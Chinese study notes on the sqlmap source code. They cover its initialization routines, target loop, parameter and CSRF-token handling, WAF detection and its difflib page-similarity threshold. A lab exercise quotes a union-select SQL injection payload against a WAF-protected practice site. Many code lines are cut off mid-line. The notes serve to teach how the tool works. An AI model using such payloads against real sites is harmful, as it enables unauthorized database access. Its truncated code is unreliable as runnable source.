       resolveCrossReferences()  # 消除交叉引用
       checkEnvironment()  # 检查环境
       setPaths(modulePath())  # 如果使用py2exe 作为file获取程序路径的替代 设置绝对路径
       banner()
```

###### ① `dirtyPatches()` —— 补丁函数

**作用**：**主要用来处理 sqlmap 的一些历史信息**。例如支持 Python2 升级 Python3、支持 Windows 平台的 `inet_pton()` 函数、限制 `httplib` 的最大行长度等。

> [!note] 原文定位
> **"这些操作对 sqlmap 的实际功能影响并不是特别大，属于保证用户体验和系统设置的正常选项，我们不需要过多关心。"**

```python
def dirtyPatches():
   """
   Place for "dirty" Python related patches
   """
   # accept overly long result lines (e.g. SQLi results in HTTP header respons
   _http_client._MAXLINE = 1 * 1024 * 1024
   # prevent double chunked encoding in case of sqlmap chunking (Note: Python3
   if six.PY3:
       if not hasattr(_http_client.HTTPConnection, "__send_output"):
           _http_client.HTTPConnection.__send_output = _http_client.HTTPConnec
       def _send_output(self, *args, **kwargs):
           if conf.get("chunked") and "encode_chunked" in kwargs:
               kwargs["encode_chunked"] = False
           self.__send_output(*args, **kwargs)
       _http_client.HTTPConnection._send_output = _send_output
   # add support for inet_pton() on Windows OS
   if IS_WIN:
       from thirdparty.wininetpton import win_inet_pton
   # Reference: https://github.com/nodejs/node/issues/12786#issuecomment-29865
   codecs.register(lambda name: codecs.lookup("utf-8") if name == "cp65001" el
   # Reference: http://bugs.python.org/issue17849
   if hasattr(_http_client, "LineAndFileWrapper"):
       def _(self, *args):
           return self._readline()
       _http_client.LineAndFileWrapper._readline = _http_client.LineAndFileWra
       _http_client.LineAndFileWrapper.readline = _
```

**补丁要点速记**：
- `_http_client._MAXLINE = 1 * 1024 * 1024` —— **接受超长结果行**（如 HTTP 响应头里的 SQLi 结果）；
- Python3 下防止 **double chunked encoding**（sqlmap 自己 chunk 时关掉 `encode_chunked`）；
- Windows 上补 `inet_pton()`（用 `thirdparty.wininetpton`）；
- `cp65001` → 注册为 `utf-8`；
- `LineAndFileWrapper` 的 `readline` 兼容补丁。

另有：

```python
   # to prevent too much "guessing" in case of binary data retrieval
   thirdparty.chardet.universaldetector.MINIMUM_THRESHOLD = 0.90
   match = re.search(r" --method[= ](\w+)", " ".join(sys.argv))
   if match and match.group(1).upper() != PLACE.POST:
       PLACE.CUSTOM_POST = PLACE.CUSTOM_POST.replace("POST", "%s (body)" % mat
   # https://github.com/sqlmapproject/sqlmap/issues/4314
   try:
       os.urandom(1)
   except NotImplementedError:
       if six.PY3:
           os.urandom = lambda size: bytes(random.randint(0, 255) for _ in ran
       else:
           os.urandom = lambda size: "".join(chr(random.randint(0, 255)) for _
```

- `MINIMUM_THRESHOLD = 0.90`：防止在**二进制数据检索**时做过多的"猜测"；
- `os.urandom` 不可用时的兜底（用 `random.randint` 逐字节生成）。

###### ② `resolveCrossReferences()` —— 消除交叉引用

**交叉引用示例（原文给出）**：

```python
a.py
from b import b_var
a_var = 1
b.py
from a import a_var
b_var = 2
```

→ **文件 `a.py` 和 `b.py` 互相引用导致了运行的 python 解释器报错**。

**解决方式**：把互相依赖的函数/对象在运行时统一"挂载"到对应模块上：

```python
def resolveCrossReferences():
   “””
   Place for cross-reference resolution
   “””
   lib.core.threads.isDigit = isDigit
   lib.core.threads.readInput = readInput
   lib.core.common.getPageTemplate = getPageTemplate
   lib.core.convert.filterNone = filterNone
   lib.core.convert.isListLike = isListLike
   lib.core.convert.shellExec = shellExec
   lib.core.convert.singleTimeWarnMessage = singleTimeWarnMessage
   lib.core.option._pympTempLeakPatch = pympTempLeakPatch
   lib.request.connect.setHTTPHandlers = _setHTTPHandlers
   lib.utils.search.setHTTPHandlers = _setHTTPHandlers
   lib.controller.checks.setVerbosity = setVerbosity
   lib.utils.sqlalchemy.getSafeExString = getSafeExString
   thirdparty.ansistrm.ansistrm.stdoutEncode = stdoutEncode
```

###### ③ `checkEnvironment()` —— 检查环境

**检查内容**：① **存放 sqlmap 的路径是否包含非 ASCII 字符**；② **sqlmap 的版本是否小于 1.0**。

```python
def checkEnvironment():
   try:
        os.path.isdir(modulePath())
   except UnicodeEncodeError:
       errMsg = “your system does not properly handle non-ASCII paths. “
       errMsg += “Please move the sqlmap’s directory to the other location”
       logger.critical(errMsg)
       raise SystemExit
   if LooseVersion(VERSION) < LooseVersion(“1.0”):
       errMsg = “your runtime environment (e.g. PYTHONPATH) is “
       errMsg += “broken. Please make sure that you are not running “
       errMsg += “newer versions of sqlmap with runtime scripts for older “
       errMsg += “versions”
       logger.critical(errMsg)
       raise SystemExit
   # Patch for pip (import) environment
   if “sqlmap.sqlmap” in sys.modules:
       for _ in (“cmdLineOptions”, “conf”, “kb”):
           globals()[_] = getattr(sys.modules[“lib.core.data”], _)
       for _ in (“SqlmapBaseException”, “SqlmapShellQuitException”, “SqlmapSil
           globals()[_] = getattr(sys.modules[“lib.core.exception”], _)
```

###### ④ `setPaths(modulePath())` —— 设置绝对路径

```python
def setPaths(rootPath):
   """
   Sets absolute paths for project directories and files
   """
   paths.SQLMAP_ROOT_PATH = rootPath
   # sqlmap paths
   paths.SQLMAP_DATA_PATH = os.path.join(paths.SQLMAP_ROOT_PATH, "data")
   paths.SQLMAP_EXTRAS_PATH = os.path.join(paths.SQLMAP_ROOT_PATH, "extra")
   paths.SQLMAP_SETTINGS_PATH = os.path.join(paths.SQLMAP_ROOT_PATH, "lib", "c
   paths.SQLMAP_TAMPER_PATH = os.path.join(paths.SQLMAP_ROOT_PATH, "tamper")
   paths.SQLMAP_PROCS_PATH = os.path.join(paths.SQLMAP_DATA_PATH, "procs")
   paths.SQLMAP_SHELL_PATH = os.path.join(paths.SQLMAP_DATA_PATH, "shell")
   paths.SQLMAP_TXT_PATH = os.path.join(paths.SQLMAP_DATA_PATH, "txt")
   paths.SQLMAP_UDF_PATH = os.path.join(paths.SQLMAP_DATA_PATH, "udf")
   paths.SQLMAP_XML_PATH = os.path.join(paths.SQLMAP_DATA_PATH, "xml")
   paths.SQLMAP_XML_BANNER_PATH = os.path.join(paths.SQLMAP_XML_PATH, "banner"
   paths.SQLMAP_XML_PAYLOADS_PATH = os.path.join(paths.SQLMAP_XML_PATH, "paylo
   # sqlmap files
   paths.COMMON_COLUMNS = os.path.join(paths.SQLMAP_TXT_PATH, "common-columns.
   paths.COMMON_FILES = os.path.join(paths.SQLMAP_TXT_PATH, "common-files.txt"
   paths.COMMON_TABLES = os.path.join(paths.SQLMAP_TXT_PATH, "common-tables.tx
   paths.COMMON_OUTPUTS = os.path.join(paths.SQLMAP_TXT_PATH, 'common-outputs.
   paths.SQL_KEYWORDS = os.path.join(paths.SQLMAP_TXT_PATH, "keywords.txt")
   paths.SMALL_DICT = os.path.join(paths.SQLMAP_TXT_PATH, "smalldict.txt")
   paths.USER_AGENTS = os.path.join(paths.SQLMAP_TXT_PATH, "user-agents.txt")
   paths.WORDLIST = os.path.join(paths.SQLMAP_TXT_PATH, "wordlist.tx_")
   paths.ERRORS_XML = os.path.join(paths.SQLMAP_XML_PATH, "errors.xml")
   paths.BOUNDARIES_XML = os.path.join(paths.SQLMAP_XML_PATH, "boundaries.xml"
   paths.QUERIES_XML = os.path.join(paths.SQLMAP_XML_PATH, "queries.xml")
   paths.GENERIC_XML = os.path.join(paths.SQLMAP_XML_BANNER_PATH, "generic.xml
   paths.MSSQL_XML = os.path.join(paths.SQLMAP_XML_BANNER_PATH, "mssql.xml")
   paths.MYSQL_XML = os.path.join(paths.SQLMAP_XML_BANNER_PATH, "mysql.xml")
   paths.ORACLE_XML = os.path.join(paths.SQLMAP_XML_BANNER_PATH, "oracle.xml")
   paths.PGSQL_XML = os.path.join(paths.SQLMAP_XML_BANNER_PATH, "postgresql.xm
   for path in paths.values():
       if any(path.endswith(_) for _ in (".txt", ".xml", ".tx_")):
           checkFile(path)
```

| 类别 | 路径 / 文件 |
|---|---|
| **目录** | `data`、`extra`、`lib/core/settings`、`tamper`、`data/procs`、`data/shell`、`data/txt`、`data/udf`、`data/xml`、`data/xml/banner`、`data/xml/payloads` |
| **txt 资源** | `common-columns.txt`、`common-files.txt`、`common-tables.txt`、`common-outputs.txt`、`keywords.txt`、`smalldict.txt`、`user-agents.txt`、`wordlist.tx_` |
| **xml 资源** | `errors.xml`、`boundaries.xml`、`queries.xml`；banner 下 `generic.xml`、`mssql.xml`、`mysql.xml`、`oracle.xml`、`postgresql.xml` |
| **校验** | 对所有 `.txt` / `.xml` / `.tx_` 结尾的路径调用 **`checkFile(path)`** |

> [!note] 跨平台 HOME 目录（原文原样）
> Windows：优先用 `%LOCALAPPDATA%\sqlmap`，其次 `%USERPROFILE%\Local Settings...`；否则用 `os.path.expandvars(os.path.expa...`
> 非 Windows：`os.path.expandvars(os.path.expanduser(...))`；若目录不存在则看 **`XDG_DATA_HOME`** 环境变量。

###### ⑤ `banner()` —— 打印字符画

```python
def banner():
   """
   This function prints sqlmap banner with its version
   """
   if not any(_ in sys.argv for _ in ("--version", "--api")) and not conf.get(
       result = BANNER
       if not IS_TTY or any(_ in sys.argv for _ in ("--disable-coloring", "--d
           result = clearColors(result)
       elif IS_WIN:
           coloramainit()
       dataToStdout(result, forceOutput=True)
```

> 原文 p177：banner 函数**对 sqlmap 的运行没有实际的作用**，但作者可以通过它绘制一幅字符画。**"你在构建自己工具的时候也可以考虑引入这种有趣的小函数，为你的工具增添个性化色彩，让它看起来又酷又实用。"**

###### `init()` —— 全局变量赋值与环境检查（p178-p179）

**`init` 函数完整调用列表（原文注释，高频复习表）**：

```python
def init():
   _useWizardInterface() # 启动引导模式
   setVerbosity() # 设置默认的日志输出详细度
   _saveConfig()  # 保存当前扫描的配置
   _setRequestFromFile() # 解析 request file 的文件内容
   _cleanupOptions() # 为 conf 中的参数赋初值
   _cleanupEnvironment() 
   _purge() # 清空 sqlmap 相关信息
   _checkDependencies() # 检查是否缺失依赖
   _createHomeDirectories() # 创建 output、history 目录
   _createTemporaryDirectory() # 创建临时目录
   _basicOptionValidation() # 验证部分参数值是否符合预期
   _setProxyList() # 解析 proxy file 的文件内容
   _setTorProxySettings() # 设置 tor 代理
   _setDNSServer() # 创建 DNS 服务器
   _adjustLoggingFormatter() # 初始化日志格式化工具
   _setMultipleTargets() # 解析 burp log 的文件内容
   _listTamperingFunctions() # 输出 tamper 的详细信息
   _setTamperingFunctions() # 设置后续要调用的 tamper
   _setPreprocessFunctions() # 设置处理请求的函数
   _setPostprocessFunctions() # 设置处理响应的函数
   _setTrafficOutputFP() # 创建 trafficFile 并获取文件句柄
   _setupHTTPCollector() # 创建 HAR 文件
   _setHttpChunked() # 设置 chunked 
   _checkWebSocket() # 检查 websocket 环境是否正常
   parseTargetDirect() # 解析数据库链接
   if any((conf.url, conf.logFile, conf.bulkFile, conf.requestFile, conf.googl
       _setHostname() # 设置 conf 中的 hostname
       _setHTTPTimeout() # 设置请求最大超时时间
       _setHTTPExtraHeaders() # 设置请求的 headers
       _setHTTPCookies() # 设置请求的 cookies
       _setHTTPReferer() # 设置请求的 referer
       _setHTTPHost() # 设置请求的 host
       _setHTTPUserAgent() # 设置请求的 UA
       _setHTTPAuthentication() # 设置请求的认证信息
       _setHTTPHandlers() # 设置对应的请求处理类
       _setDNSCache() # 设置 dns 缓存
       _setSocketPreConnect() 
       _setSafeVisit()
       _doSearch() # 处理 Google Dork 解析
       _setStdinPipeTargets() # 从 pipeline 中获取 targets
       _setBulkMultipleTargets() # 从文本中获取 targets
       _checkTor() # 检查 tor 代理
       _setCrawler() # 设置爬虫信息
       _findPageForms() # 寻找页面中的表单
       _setDBMS() # 设置 DBMS
       _setTechnique() # 设置检测类型
   _setThreads() # 设置线程数
   _setOS() # 设置操作系统类型
   _setWriteFile() # 设置文件写入信息
   _setMetasploit() # 设置 MSF 信息
   _setDBMSAuthentication() # 设置 DBMS 的认证信息
   loadBoundaries() # 加载 Boundaries
   loadPayloads() # 加载 Payloads
   _setPrefixSuffix() # 设置新的 prefix 和sufix
   update() # 更新 sqlmap
loadQueries() # 加载queries
```

> [!note] 复习建议（原文 p179）
> **"其实我们只需要根据后面的注释，了解每个函数大概实现的功能就可以了……实际上，这里只是会初步解析命令行传入的参数，并不涉及到大部分函数的调用过程，在这里我们不需要理解的很细致，我们的核心关注点应该在注入逻辑上。"**
> 但要记住三个"承上启下"的函数：**`loadBoundaries()` / `loadPayloads()` / `loadQueries()`** —— 它们正好加载了前面介绍的 `boundaries.xml`、`payloads/`、`queries.xml`。

#### 总结与思考题（p180-p181）

**本讲回顾**：sqlmap 作为业内知名且常用的 SQL 自动化注入工具，**已经持续维护了超过 10 年的时间**。在了解如何获取代码以及如何搭建运行环境后，进一步学习了 sqlmap 设计原理的相关知识（如配置文件介绍）；随后梳理了初始化流程——**全局变量初始化、命令行参数解析、全局变量赋值以及环境检查**这四个通用步骤。

> [!info] 建议复习原书图表：第 181 页 - sqlmap 工作原理图（作者自绘）
> 一句话概括：该图把 sqlmap 从"初始化"到"预注入（起手式）"再到"正式注入"串成一条主线；
> 核心结论是**初始化流程只解决"环境 + 参数"，真正的注入能力来自 `boundaries.xml` 与 `payloads/` 这两个数据驱动的配置**——改 XML 就等于改 sqlmap 的攻击能力。

> [!question] 思考题（原文）
> sqlmap 的初始化流程有什么值得改进的地方吗？

---

### 15 自动化注入神器（二）：sqlmap 的设计架构解析（p183）

> [!tip] 本讲定位
> 提出一个好问题：**"如果让你来设计一个自动化注入测试工具，将平时手动实现的 SQL 注入测试步骤转化为机器的自动化实现，会遇到什么困难吗？"**
> **关键差异**：自动化注入的主要难点与人工注入有差异——**人工很容易判断目标是否受到 WAF 保护，也可以更好地观测注入结果，而让机器做同样的事情则不容易**。
> 本讲拆解 `start` 函数的四个部分：**准备工作、循环遍历目标、处理输入参数、判断 waf 的存在**，并引出核心概念**页面相似度**。

#### `start` 函数总览（p184-p185）

**文档字符串（原文原样）**：

```python
@stackedmethod
def start():
   """
   This function calls a function that performs checks on both URL
   stability and all GET, POST, Cookie and User-Agent parameters to
   check if they are dynamic and SQL injection affected
   """
```

**四个部分**：

| # | 部分 | 主要工作 |
|---|---|---|
| 1 | **准备工作** | 针对目标的配置工作 |
| 2 | **循环遍历目标** | 用 `for` 循环对每个目标执行：检测网络连通性、检测是否使用随机 UA、是否配置 POST 数据、提取检测参数、过滤用户排除的目标 |
| 3 | **处理输入参数** | 设置存储信息和配置结果文件，针对性处理请求数据（在 `setRequestParams` 函数中） |
| 4 | **判断 waf 的存在** | 连通性检测 + WAF 检测 |

**start 函数开头（原样保留）**：

```python
   # 这个配置并没有体现在命令行上，属于测试功能，可忽略。
   if conf.hashFile:
       crackHashFile(conf.hashFile)
   if conf.direct:
       initTargetEnv()
       setupTargetEnv()
       action()
       return True
   
   # 这个配置设定url和爬虫深度。
   if conf.url and not any((conf.forms, conf.crawlDepth)):
       kb.targets.add((conf.url, conf.method, conf.data, conf.cookie, None))
       if conf.configFile and not kb.targets:
       errMsg = "you did not edit the configuration file properly, set "
       errMsg += "the target URL, list of targets or google dork"
       logger.error(errMsg)
       return False
   if kb.targets and isListLike(kb.targets) and len(kb.targets) > 1:
       infoMsg = "found a total of %d targets" % len(kb.targets)
       logger.info(infoMsg)
   targetCount = 0
   initialHeaders = list(conf.httpHeaders)
   for targetUrl, targetMethod, targetData, targetCookie, targetHeaders in kb.
       # 这个配置输出目标数量信息。
       targetCount += 1
       try:
           if conf.checkInternet:
               infoMsg = "checking for Internet connection"
               logger.info(infoMsg)
```

> [!note] 特殊分支
> - `conf.hashFile` → 直接调用 `crackHashFile()`（**哈希破解模式**，与注入无关，原文标注为测试功能）；
> - `conf.direct` → **直连数据库模式**：`initTargetEnv()` → `setupTargetEnv()` → `action()` 后直接 `return True`（跳过 HTTP 流程）。

#### 循环遍历目标（p186-p187）

```python
for targetUrl, targetMethod, targetData, targetCookie, targetHeaders in kb.targ
   targetCount += 1
   try:
       # 网络连通性测试
       if conf.checkInternet:
           infoMsg = "checking for Internet connection"
           logger.info(infoMsg)
           if not checkInternet():
               warnMsg = "[%s] [WARNING] no connection detected" % time.strfti
               dataToStdout(warnMsg)
               valid = False
               for _ in xrange(conf.retries):
                   if checkInternet():
                       valid = True
                       break
                   else:
                       dataToStdout('.')
                       time.sleep(5)
               if not valid:
                   errMsg = "please check your Internet connection and rerun"
                   raise SqlmapConnectionException(errMsg)
               else:
                   dataToStdout("\n")
       conf.url = targetUrl
       conf.method = targetMethod.upper().strip() if targetMethod else targetM
       conf.data = targetData
       conf.cookie = targetCookie
       conf.httpHeaders = list(initialHeaders)
       conf.httpHeaders.extend(targetHeaders or [])
```

**网络连通性重试机制**：失败后按 **`conf.retries`** 次重试，**每次间隔 `time.sleep(5)`**（5 秒），每次输出一个 `.`；全部失败则抛出 `SqlmapConnectionException`。

**数据提取**：系统会提取一系列会在 HTTP 请求中用到的数据，**包括请求的网址、cookies 信息等**。

**请求参数检查的 3 个子步骤**：
1. **配置随机的 User-Agent 信息**；
2. **判断用户是否指定了用 POST 方式上传的数据**；
3. **对目标的 url 进行合理性检查**。

```python
# 配置随机UA信息
if conf.randomAgent or conf.mobile:
   for header, value in initialHeaders:
       if header.upper() == HTTP_HEADER.USER_AGENT.upper():
           conf.httpHeaders.append((header, value))
           break
# ...
# 判断是否指定了POST数据
if conf.data:
# Note: explicitly URL encode __ ASP(.NET) parameters (e.g. to avoid problems w
conf.data = re.sub(r"\b(__\w+)=([^&]+)", lambda match: "%s=%s" % (match.group(1
conf.httpHeaders = [conf.httpHeaders[i] for i in xrange(len(conf.httpHeaders)) 
# ...
# URL合理性检查
initTargetEnv()
parseTargetUrl()
```

> [!warning] 高频易错点：缓存检查（原文称之为"魔法操作"）
> 原文 p188：**"sqlmap 会判断当前的查询在缓存中是否存在，如果存在，就说明 sqlmap 之前已经进行过同样的检查了，这时它就会跳过当前的检查目标；如果当前查询不存在，才会执行 SQL 注入攻击。"**
> **作者亲历的坑**：**"我就曾经对同一目标执行多次 SQL 注入攻击，然后陷入了这个问题中，排查了很久才得以脱身。"**
> → 重复跑同一个目标却"没反应"时，第一反应应该是**清缓存 / 换输出目录**。

**已检测漏洞主机的跳过逻辑**：

```python
if testSqlInj and conf.hostname in kb.vulnHosts:
   if kb.skipVulnHost is None:
       message = "SQL injection vulnerability has already been detected "
       message += "against '%s'. Do you want to skip " % conf.hostname
       message += "further tests involving it? [Y/n]"
       kb.skipVulnHost = readInput(message, default='Y', boolean=True)
   testSqlInj = not kb.skipVulnHost
if not testSqlInj:
   infoMsg = "skipping '%s'" % targetUrl
   logger.info(infoMsg)
   continue
```

#### 处理输入参数：`_setRequestParams()`（p188-p190）

**该函数覆盖的参数位置（原文注释）**：**get、post、注入点标记、cookie、header 以及 csrf-token**。

```python
def _setRequestParams():
# ...  
# 检查请求的get参数，若有将它存储起来，供测试时使用。
   if conf.parameters.get(PLACE.GET):
       parameters = conf.parameters[PLACE.GET]
       paramDict = paramToDict(PLACE.GET, parameters)
       if paramDict:
           conf.paramDict[PLACE.GET] = paramDict
           testableParameters = True
```

| 位置 | 处理逻辑 |
|---|---|
| **GET** | `conf.parameters[PLACE.GET]` → `paramToDict` → 存入 `conf.paramDict[PLACE.GET]` |
| **POST** | `conf.method == HTTPMETHOD.POST and conf.data is None` 时警告 `detected empty POST body` 并置 `conf.data = ""`；随后 `conf.parameters[PLACE.POST] = conf.data` |
| **无 GET/POST 时的兜底** | 若 `re.search(URI_INJECTABLE_REGEX, conf.url, re.I)` 匹配且没有其它参数 → 警告"you've provided target URL without any GET parameters (e.g. 'http://www.site.com/article.php?id=1') and without providing any POST parameters through option '--data'"，并询问 **"do you want to try URI injections in the target URL itself? [Y/n/q]"** |
| **注入点标记** | 遍历 `((PLACE.URI, conf.url), (PLACE.CUSTOM_POST, conf.data), (PL...)`；用 `PROBLEMATIC_CUSTOM_INJECTION_PATTERNS` 清洗后判断 **`kb.customInjectionMark`**（即 `*`，见第 15 讲实战中的 payload 两侧星号）；找到则以 `"%s #%d%s" % (header, i + 1, kb.customInjectionMark)` 为键存入 `conf.paramDict[place]` |
| **Cookie** | `conf.cookie` → `conf.parameters[PLACE.COOKIE]` → `paramToDict` → `conf.paramDict[PLACE.COOKIE]` |
| **Header** | 遍历 `conf.httpHeaders`；注释指出 **"Url encoding of the header values should be avoided"**；特别地 `USER_AGENT` 头会被 `urldecode` 后放入 `conf.parameters[PLACE.USER_AGENT]` |
| **CSRF Token** | 见下 |

**CSRF Token 处理**（呼应第 05 讲 **CSRF**）：

```python
# 检查csrf token参数。
#当csrf token参数存在。
if conf.csrfToken:
# 检查get、post、cookie、header values参数中是否有anti-csrf token参数。（anti-csrf to
   if not any(re.search(conf.csrfToken, ' '.join(_), re.I) for _ in (conf.para
       errMsg = "anti-CSRF token parameter '%s' not " % conf.csrfToken._origin
       errMsg += "found in provided GET, POST, Cookie or header values"
# 如果这些参数中都没有anti-csrf token参数，那么系统会报错。
       raise SqlmapGenericException(errMsg)
# 当csrf token参数不存在。
else:
   for place in (PLACE.GET, PLACE.POST, PLACE.COOKIE):
       if conf.csrfToken:
           break
# 判断注入点标记的参数是否需要csrf token信息。
       for parameter in conf.paramDict.get(place, {}):
           if any(parameter.lower().count(_) for _ in CSRF_TOKEN_PARAMETER_INF
               message = "%sparameter '%s' appears to hold anti-CSRF token. " 
               message += "Do you want sqlmap to automatically update it in fu
               if readInput(message, default='N', boolean=True):
                   class _(six.text_type):
                       pass
# 设置csrf token参数。
                   conf.csrfToken = _(re.escape(getUnicode(parameter)))
                   conf.csrfToken._original = getUnicode(parameter)
                   break
```

> [!note] 为什么要处理 CSRF Token
> 若目标表单带 anti-CSRF token，**每次请求 token 都会变**，不自动更新则注入 payload 会被当成非法请求拒绝。sqlmap 会**自动识别** `CSRF_TOKEN_PARAMETER_INF` 匹配的参数名，并询问是否自动更新（默认 `N`）。

#### 检测 WAF（p190-p191）

**流程**：

```python
setupTargetEnv()
# 如果连接不上，跳过当前测试目标。
if not checkConnection(suppressOutput=conf.forms):
   continue
# ...
# 如果可以连接上，判断目标是否存在waf。
checkWaf()
```

**为什么必须先判 WAF**：**WAF 的存在会对 sqlmap 的 SQL 注入测试有很大的影响**，所以 sqlmap 会在注入测试前判断 WAF 是否存在。

**`checkWaf()` 实现**：

```python
# 判断waf是否存在。 
def checkWaf():
# ...
# 默认设置为没有waf，并且配置容易引起waf拦截的payload。
retVal = False
payload = "%d %s" % (randomInt(), IPS_WAF_CHECK_PAYLOAD)
# 根据注入点的位置，决定payload插入的位置，然后发送测试请求，获取响应的返回值。
if PLACE.URI in conf.parameters:
   place = PLACE.POST
   value = "%s=%s" % (randomStr(), agent.addPayloadDelimiters(payload))
else:
   place = PLACE.GET
   value = "" if not conf.parameters.get(PLACE.GET) else conf.parameters[PLACE
   value += "%s=%s" % (randomStr(), agent.addPayloadDelimiters(payload))
# ...
   try:
# 判断retVal即页面相似度和预设的阈值大小比较关系。
       retVal = (Request.queryPage(place=place, value=value, getRatioValue=Tru
   except SqlmapConnectionException:
       retVal = True
   finally:
       kb.matchRatio = None
# ...
   if retVal:
# ...
       message = "are you sure that you want to "
       message += "continue with further target testing? [Y/n] "
```

**原理拆解**：
1. 从准备好的文件中获取**容易引起 WAF 响应的代码片段组**（`IPS_WAF_CHECK_PAYLOAD`）；
2. 结合之前设置的**注入位置信息**，把它组合成一个 payload 发送给目标；
3. 获取该 payload 响应的值，**将这个值和正常的响应做比较，计算出页面相似度的值**；
4. **通过比较页面相似度的值和设定的阈值，sqlmap 可以判定目标是否被 WAF 保护**：
   - **小于设定的阈值** → 两个页面内容差别很大 → **认定目标被 WAF 保护**；
   - **否则** → 认为目标没有 WAF 保护。

> [!note] 特殊情况
> `except SqlmapConnectionException: retVal = True` —— **连接异常也被判定为"有 WAF"**（保守策略，避免把拦截误判为网络问题）。

#### 页面相似度（p192-p193）

**定义**：两个页面内容相似程度的衡量系数。

**实现**：sqlmap 计算页面相似度**主体使用的是 `difflib` 模块中的 `SequenceMatcher` 功能**，该功能用于比较**可哈希类型的序列**的相似程度。**可哈希类型序列指的是不可变的数据结构，例如字符串、元组等**。

**算法**：结果为 **`2M/T`**：

| 变量 | 含义 |
|---|---|
| **M** | a 和 b **相同部分的长度** |
| **T** | a 和 b 的**长度之和** |

**示例（原文原样）**：

```python
import difflib
a='abcd'
b='ab123'
seq=difflib.SequenceMatcher(None,a,b)
d=seq.ratio()
print(d)
# d=0.44444444... 
```

**计算过程**：a 和 b 相同部分为 `ab`，所以 **M = 2**；T 为 a 和 b 的长度之和 = 4 + 5 = **9**；因此结果为 **$2 \times 2 / 9 = 0.4444\ldots$**

> [!warning] 阈值
> 第 16 讲补充：**默认页面相似度阈值常量为 `IPS_WAF_CHECK_RATIO`，位于 `lib/core/settings.py`，大小为 `0.5`**。
> `retVal = (Request.queryPage(...) < IPS_WAF_CHECK_RATIO)` → **小于 0.5 判定为存在 WAF**。

#### 实战训练：安全狗 4.0 靶场（p193-p194）

**环境**：打开谜团中的"**安全狗 4.0 靶场**"，访问靶场 **80 端口**下的 **`inject.php`** 路径——这是一个**有 WAF 保护的网站**，需要通过 GET 方式上传一个名为 **`id`** 的参数。

**易被 WAF 拦截的 payload（原文原样）**：

```text
*1' and 1=2 union select database(),2 --+*
```

> [!note] payload 两侧的 `*`
> 这正是 sqlmap 的 **`kb.customInjectionMark`（自定义注入点标记）**——用 `*` 显式标出注入位置，对应 `_setRequestParams()` 中的注入点标记处理逻辑。

**两种响应对比（原文原样）**：

```text
# 正常响应
talent&nbspsec<br /><br/>SELECT first_name,last_name FROM users WHERE user_id =
# waf拦截的响应
您的请求带有不合法参数，已被网站管理员设置拦截!可能原因：您提交的内容包含危险的攻击请求。
```

**结论**：计算发现它们的**页面相似度为零**，这符合预期——**存在 WAF 的拦截时，使用 payload 前后的页面相似度就会较低**。

> [!info] 建议复习原书图表：第 184 页 - start 函数拆解图（作者自绘）
> 一句话概括：该图把 `start()` 切成"准备工作 → 循环遍历目标 → 处理输入参数 → 判断 WAF 是否存在"四块并标注各自子任务；
> 核心结论是**sqlmap 在真正发注入 payload 之前，先花大量步骤做"环境确认"（连通性、参数抽取、WAF 探测），因为自动化最大的不确定性来自"目标到底会不会正常回话"**。

#### 总结与思考题（p194-p195）

**本讲回顾**：分析了 `start` 函数的源代码，了解到它具有很多功能，包括**循环处理针对目标配置、测试网络连通性、配置 HTTP 请求信息、以及判断 WAF 是否存在**。

**WAF 判断的核心结论**：sqlmap 会**使用易于引起 WAF 拦截的 payload 来获取响应**，并将它和**不使用 payload 的正常响应**进行比较，通过它们的**相似度**来判断 WAF 存在。**如果页面相似度高，就认为目标没有 WAF 的保护，否则就认为有 WAF 的保护。**

> [!question] 思考题（原文）
> **页面相似度判断的阈值应该与哪些因素相关呢？**

> [!note] 留言精华（读者 DoHer4S，p196）
> 1. 提出一个真实难题：**很多 WAF 设备会阻断恶意 IP 地址**——标记该 IP 后，某一时间段内该 IP 发送的请求都会被拦截。**那么在没有设置 WAF 的响应内容时，怎么判断"未响应"是 WAF 拦截还是网络问题呢？**
> 2. 对思考题的回答：**在拥有返回报文内容信息的时候，先消除相同的响应页面代码**——**页脚、页眉、网页标识、网页类型、内容类别、标题、关键词、摘要、正文、相关链接等容易重复的要素**——**再使用算法进行对比**。
> → 这与 sqlmap 后续版本引入的"**先剥离模板、再比对**"思路一致，是页面相似度算法的经典优化方向。

---

### 16 自动化注入神器（三）：sqlmap 的核心实现拆解（p197）

> [!tip] 本讲定位
> 上节课给出了页面相似度的一个简单示例，但没讲**它是如何计算出来的**。本讲从 `checkWaf` 出发，一路追到 `queryPage` → `comparison` → `_comparison` → `_adjust`，把**页面相似度算法完整拆开**。
> 一句话：**掌握了这个算法，就掌握了 sqlmap "机器如何代替人眼判断响应差异"的核心。**

#### 再看 `checkWaf` 函数（p197-p198）

**关键代码（原样保留）**：

```python
try:
   retVal = (Request.queryPage(place=place, value=value, getRatioValue=True, n
```

**阈值常量**：**`IPS_WAF_CHECK_RATIO`**，位于 **`lib/core/settings.py`**，**大小为 0.5**。

**判定逻辑**：系统会判断 `Request.queryPage` 函数的返回值是否**小于** `IPS_WAF_CHECK_RATIO`，**如果小于，就认为存在 waf，否则认为不存在 waf**。

#### `Request.queryPage` 函数（p198-p199）

**传入参数（原样保留）**：

```python
#传入到该函数的参数
place=place 
value=value 
getRatioValue=True 
noteResponseTime=False 
silent=True 
raise404=False 
disableTampering=True
```

| 参数 | 值 | 含义 |
|---|---|---|
| `place` | `place` | 注入位置（GET / POST / URI / Cookie / Header…） |
| `value` | `value` | 待发送的 payload 值 |
| `getRatioValue` | `True` | **要求返回页面相似度（而非布尔值）** |
| `noteResponseTime` | `False` | 不记录响应时间 |
| `silent` | `True` | 静默模式 |
| `raise404` | `False` | 不把 404 当异常 |
| `disableTampering` | `True` | **禁用 tamper 脚本**（WAF 探测阶段要保持 payload 原始形态，才能触发 WAF） |

**函数主体（关键片段）**：

```python
def queryPage(value=None, place=None, content=False, getRatioValue=False, silen
# ...
# 对参数进行定义
   get = None
   post = None
   cookie = None
   ua = None
   referer = None
   host = None
# ...
   page = None
   pageLength = None
   uri = None
   code = None
# ...
     payload = agent.extractPayload(value)
# 请求参数的配置。
   if PLACE.GET in conf.parameters:
       get = conf.parameters[PLACE.GET] if place != PLACE.GET or not value els
# ...
# 用配置好的请求参数获取页面信息。
           page, headers, code = Connect.getPage(url=conf.csrfUrl or conf.url,
# ...
# 由于传入的参数中getRatioValue为真，进入到if条件中，它会返回两个comparsion的结果，所以返回
   if getRatioValue:
       return comparison(page, headers, code, getRatioValue=False, pageLength=
   else:
       return comparison(page, headers, code, getRatioValue, pageLength
```

**三步流程**：
1. 定义需要的参数（`get`/`post`/`cookie`/`ua`/`referer`/`host`）；
